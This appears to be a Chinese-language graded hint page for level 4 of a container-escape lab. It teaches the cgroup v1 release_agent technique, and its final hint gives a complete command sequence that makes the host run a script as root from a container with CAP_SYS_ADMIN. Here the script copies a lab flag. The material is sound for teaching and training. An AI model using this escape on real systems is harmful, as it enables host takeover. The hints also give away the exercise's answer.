# 第 4 关 · 分级提示

一次看一条。这一关比前几关难，需要理解 cgroup v1 的 `release_agent`。

<details>
<summary>提示 1 —— 你多了什么能力</summary>

```bash
grep CapEff /proc/self/status     # 比默认容器多了 CAP_SYS_ADMIN 位
```

`CAP_SYS_ADMIN` 能干很多事，其中之一是**挂载 cgroup 文件系统**。默认容器做不到，你可以。
</details>

<details>
<summary>提示 2 —— cgroup v1 的 release_agent 是什么</summary>

cgroup v1 里，一个 cgroup 可以设 `notify_on_release=1`。当这个 cgroup 里**最后一个进程退出**时，内核会执行该层级 `release_agent` 文件里写的那个程序——而且是**以宿主机 root 身份**执行。

思路：自己挂一个 cgroup 层级，把 `release_agent` 指向一个脚本，再触发「最后一个进程退出」，内核就替你在宿主机上跑那个脚本。
</details>

<details>
<summary>提示 3 —— 脚本要放在宿主机找得到的路径</summary>

`release_agent` 在宿主机上执行，所以脚本得放在**宿主机视角**能找到的路径。容器 rootfs 在宿主机上的真实路径，能从 `/proc/self/mountinfo` 的 `upperdir=` 里读到：

```bash
sed -n 's/.*upperdir=\([^,]*\).*/\1/p' /proc/self/mountinfo | head -1
```

把脚本写进容器的 `/`（= 那个 upperdir），`release_agent` 就按宿主机路径 `<upperdir>/脚本名` 指过去。
</details>

<details>
<summary>提示 4 —— 完整步骤</summary>

```sh
mkdir -p /tmp/cg
mount -t cgroup -o none,name=esc cgroup /tmp/cg      # 挂一个命名 cgroup 层级（要 SYS_ADMIN）
mkdir -p /tmp/cg/x
echo 1 > /tmp/cg/x/notify_on_release
hp=$(sed -n 's/.*upperdir=\([^,]*\).*/\1/p' /proc/self/mountinfo | head -1)
echo "$hp/cmd" > /tmp/cg/release_agent                # release_agent 指向宿主机可见路径
# 写一个「在宿主机上执行」的脚本：把 flag 复制到容器能读到的地方
printf '#!/bin/sh\ncat /opt/escape-lab/flags/04 > %s/flagout\n' "$hp" > /cmd
chmod +x /cmd
sh -c "echo \$\$ > /tmp/cg/x/cgroup.procs"            # 进程加入再退出，触发 release_agent
sleep 1
cat /flagout                                          # flag 被宿主机 root 复制了出来
```

完整参考见 [`walkthrough.md`](walkthrough.md)。
</details>
